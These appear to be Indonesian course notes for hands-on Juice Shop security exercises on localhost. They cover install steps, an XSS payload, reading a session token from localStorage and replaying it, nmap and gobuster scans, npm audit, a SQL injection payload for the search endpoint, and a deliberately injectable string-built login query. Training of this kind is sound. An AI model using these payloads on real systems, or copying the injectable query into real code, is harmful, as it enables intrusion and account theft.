# Studi Kasus Bab 1

## Instalasi

git clone https://github.com/juice-shop/juice-shop.git
cd juice-shop
npm install
npm start

## XSS

<img src=x onerror=alert(1)>

# Studi Kasus Bab 2

## Ekstrak Token

let token = localStorage.getItem(‘token’);
console.log(token);

## Penggunaan Token

curl -X GET http://localhost:3000/rest/basket/1 \
 -H "Authorization: Bearer <TOKEN>"

# Studi Kasus Bab 3

## Nmap

nmap -sV -sC -p 3000 127.0.0.1

## Gobuster

sudo apt install dirb
gobuster dir \
 -u http://127.0.0.1:3000 \
 -w /usr/share/dirb/wordlists/common.txt \
 --exclude-length 75002

# Studi Kasus Bab 4

## Audit

cd juice-shop
npm audit

# Studi Kasus Bab 5

## Payload SQLi

curl -G "http://localhost:3000/rest/products/search" \
 --data-urlencode "q=test')) OR 1=1--"

# Studi Kasus Bab 6

## Asumsi Kasaran Kode

let query = "SELECT \* FROM Users WHERE email = '" + req.body.email + "' AND password = '" + req.body.password + " ' ";
db.sequelize.query(query);
